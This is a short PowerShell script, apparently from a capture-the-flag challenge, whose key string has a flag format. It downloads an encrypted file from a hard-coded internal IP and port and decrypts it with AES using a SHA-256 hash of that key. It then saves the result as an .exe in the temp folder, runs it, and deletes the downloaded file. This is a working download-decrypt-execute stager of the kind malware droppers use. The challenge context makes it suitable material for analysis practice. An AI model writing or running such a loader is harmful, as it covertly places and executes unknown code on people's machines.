
param(
    [string]$Url = "http://10.106.151.187:8080/download",  
    [string]$OutPlainText = "$env:TEMP\decrypted.exe", 
    [string]$KeyString = "ARKAV{h4tI_hAti_Di_lnternet}",
    [string]$IVString = "CTFaRkaviDia10.0"
)

try {
    $tempFile = Join-Path $env:TEMP ("download_" + [guid]::NewGuid().ToString() + ".bin")
    Invoke-WebRequest -Uri $Url -OutFile $tempFile -UseBasicParsing -Headers @{ "ngrok-skip-browser-warning" = "true" }

    $data = [System.IO.File]::ReadAllBytes($tempFile)
    Write-Host "Downloaded size:" $data.Length
    Write-Host "first bytes:" $data[0..15]

    $cipher = $data 

    $iv = [System.Text.Encoding]::UTF8.GetBytes($IVString)


if ($iv.Length -ne 16) {
throw "IV must be exactly 16 bytes."
} 
    $key = (New-Object System.Security.Cryptography.SHA256Managed).ComputeHash([System.Text.Encoding]::UTF8.GetBytes($KeyString))

    $aes = [System.Security.Cryptography.Aes]::Create()
    $aes.KeySize = 256
    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $aes.Key = $key
    $aes.IV = $iv

    $decryptor = $aes.CreateDecryptor()
    $ms = New-Object System.IO.MemoryStream
    $cs = New-Object System.Security.Cryptography.CryptoStream($ms, $decryptor, [System.Security.Cryptography.CryptoStreamMode]::Write)
    $cs.Write($cipher, 0, $cipher.Length)
    $cs.Close()
    $plain = [System.Text.Encoding]::UTF8.GetString($ms.ToArray())

   [System.IO.File]::WriteAllBytes($OutPlainText, $ms.ToArray())

    Write-Host "Decrypted payload saved to $OutPlainText"

    Start-Process -FilePath $OutPlainText
}
catch {
    Write-Error "Decryption failed: $_"
}
finally {
    if (Test-Path $tempFile) { Remove-Item $tempFile -ErrorAction SilentlyContinue }
}